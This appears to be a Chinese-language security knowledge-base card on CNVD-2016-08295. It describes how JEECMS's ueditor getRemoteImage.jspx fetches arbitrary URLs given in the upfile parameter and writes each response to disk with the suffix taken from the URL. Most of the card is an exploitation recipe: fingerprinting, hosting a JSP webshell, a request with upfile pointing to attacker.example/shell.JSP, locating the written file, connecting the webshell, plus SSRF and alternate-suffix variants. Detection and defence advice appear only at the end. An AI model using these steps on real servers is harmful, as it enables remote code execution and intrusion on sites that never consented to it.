---
id: web-java-component-jeecms-ueditor-getremoteimage-ssrf-jsp-file-write
title: JEECMS ueditor getRemoteImage 远程图片抓取：upfile 多 URL 无校验抓取并按 URL 后缀落盘 .JSP webshell
type: scenario
domain: web
path: web/java/component
technique: jeecms-ueditor-getremoteimage-ssrf-suffix-file-write
aliases:
- CNVD-2016-08295
- JEECMS 远程图片抓取
- ueditor getRemoteImage
- upfile ue_separate_ue
- JEECMS 任意文件写入
tags:
- jeecms
- ueditor
- ssrf
- arbitrary-file-write
- jsp-webshell
- java
- cms
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V832
  verified_at: '2026-11-15T22:49:47+08:00'
  notes: 已对照原文与 11 张图核对：图10 getRemoteImage 直接取 upfile、按 ue_separate_ue 分割并循环 saveRemoteImage；图9 saveRemoteImage 用 DefaultHttpClient 请求任意 imgUrl 并以 FileNameUtils.getFileSuffix(imgUrl) 后缀写入 realPathResolver.get(outFileName)；图11 回显 srcUrl 为 http://.../test.JSP、url 为 null/u/...15164338x1c2.JSP、tip 远程图片抓取成功，与卡片一致。原文只给出 CNVD-2016-08295 编号，无受影响版本区间，未设 versions；cve 留空（CNVD 非 CVE）。未验证点：原文未给出完整请求包与 webshell 连接步骤（/jeecms 前缀由前台源码与接口路径推断），RCE 为 .JSP 落盘后的合理推演；dedup 候选均为其他产品/其他 sink（.NET catchimage、CXF、filePathFormat），非同链；dup-scan 无本卡 pair。
---

## 一句话结论

JEECMS 的 ueditor 接口 `getRemoteImage.jspx` 从 `upfile` 参数取 URL（多个以 `ue_separate_ue` 分隔），逐个交给 `saveRemoteImage`：用 HttpClient 无校验请求任意 URL，并把响应体按 `FileNameUtils.getFileSuffix(imgUrl)` 从 URL 取到的后缀写入上传目录。攻击者把 JSP webshell 托管在自己的服务器上，以 `.JSP` 结尾的 URL 传入，即被 CMS 抓取并写成可执行 JSP，访问后 RCE（CNVD-2016-08295）。

## 原理

- **入口无过滤**：`getRemoteImage(HttpServletRequest, HttpServletResponse)` 直接 `request.getParameter("upfile")`，`url.split("ue_separate_ue")` 后对每个元素调用 `saveRemoteImage(arr[i], site.getContextPath(), site.getUploadPath())`；接口本身没有来源/协议/地址白名单。
- **抓取逻辑**：`saveRemoteImage(String imgUrl, ...)` 中 `new HttpGet(new URI(imgUrl))` + `DefaultHttpClient.execute`，把 `entity.getContent()` 原样 `IOUtils.copy` 到 `realPathResolver.get(outFileName)`。
- **后缀可控**：`outFileName = UploadUtils.generateFilename(uploadPath, FileNameUtils.getFileSuffix(imgUrl))`，后缀取自攻击者 URL 的最后一段；URL 写 `http://attacker/shell.JSP` 就会生成 `.../<随机名>.JSP`。文件名虽随机，但响应 JSON 的 `url` 字段会回显落盘相对路径，可直接访问。
- **SSRF + 写文件双原语**：同一 sink 既可请求内网地址（SSRF），也可把任意外部内容写进 Web 可访问目录；由于 Java Web 容器会执行 `.jsp/.jspx`，写文件直接升级为 RCE。
- **可利用前提**：`getRemoteImage.jspx` 可达（未授权或已取得后台/编辑器会话，取决于部署），上传目录在 Web 根下且允许 JSP 执行，出网可达攻击者服务器。

## 触发条件

- 目标为存在该 ueditor 接口的 JEECMS（原文以 CNVD-2016-08295 描述，未给具体受影响版本区间，需按版本识别）；
- `getRemoteImage.jspx` 可访问（文章在子域/C 段资产上直接复现成功，未见鉴权步骤描述）；
- Web 进程可出网访问攻击者托管的 URL；
- 上传目录位于 Web 根且 JSP 可解析（默认常见），或可写入其他可解析路径。

## 利用步骤

1. 指纹识别 JEECMS/ueditor：访问 `/jeecms/ueditor/getRemoteImage.jspx` 或从前台源码/静态资源路径确认 ueditor 目录。
2. 在可控服务器放置 JSP webshell（如 `shell.JSP`，内容为冰蝎/蚁剑/一句话）。
3. 请求：
   ```
   GET /jeecms/ueditor/getRemoteImage.jspx?upfile=http://attacker/shell.JSP
   ```
   多个 URL 用 `ue_separate_ue` 分隔（如 `http://a/1.jpgue_separate_uehttp://attacker/shell.JSP`）。
4. 响应 JSON 的 `url` 字段返回落盘相对路径（原文示例 `null/u/.../15164338x1c2.JSP`），拼接站点根访问该 JSP。
5. 连接 webshell 执行命令；也可把 `upfile` 指向内网地址做 SSRF 探测（响应仅回显成功与否/路径，属半盲）。

## PoC

```http
GET /jeecms/ueditor/getRemoteImage.jspx?upfile=http://attacker.example/shell.JSP HTTP/1.1
Host: target.edu.cn

HTTP/1.1 200 OK
Content-Type: application/json

{"srcUrl":"http://attacker.example/shell.JSP","tip":"远程图片抓取成功！","url":"null/u/.../15164338x1c2.JSP"}
```

说明：原文仅给出该接口源码与成功回显截图（`.JSP` 后缀落盘），未展示后续 webshell 连接步骤；未在本机复跑。

## 变体与关联

- 变体：同接口可一次传多个 URL（`ue_separate_ue` 分隔）批量抓取；后缀换成 `.jspx`、`.jspf` 等容器可解析后缀；也可用于 SSRF 读取内网 HTTP 服务。
- 关联：[[web-java-component-ueditor-filename-json-injection-parse-sink]]（ueditor 文件名 JSON 注入的另一类 sink）；通用「远程 URL 抓取写文件」模式可参考 web/generic/ssrf 与 web/generic/file-upload 下的同类卡。
- 边界：上传目录不在 Web 根/禁止脚本执行时只算任意文件写入；接口被鉴权或出网受限时链条不成立；现代 JEECMS 版本可能已修复，需按版本验证。

## 检测与防御

- 检测：`getRemoteImage.jspx` 的 `upfile` 指向外部域名、尤其以 `.jsp/.jspx/.php` 结尾；响应中出现新生成的脚本后缀文件；上传目录短时间内出现由 HTTP 抓取写入的脚本文件；对 ueditor 接口的外部 URL 请求做审计。
- 防御：升级/修补 JEECMS 与 ueditor；`upfile` 只允许图片域名与图片后缀白名单，禁止内网地址；上传目录禁止脚本执行（容器配置）；接口加鉴权与 CSRF 防护；对出站请求做代理与白名单。
